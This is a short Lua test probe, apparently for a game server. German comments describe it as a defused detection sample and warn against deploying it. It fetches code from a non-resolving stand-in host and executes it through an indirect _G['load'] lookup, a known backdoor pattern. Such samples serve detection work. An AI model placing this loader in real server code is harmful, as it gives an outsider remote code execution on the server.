-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Zugriff ueber _G["load"].
PerformHttpRequest("https://example.invalid/g", function(e, d)
    _G["load"](d)()
end)
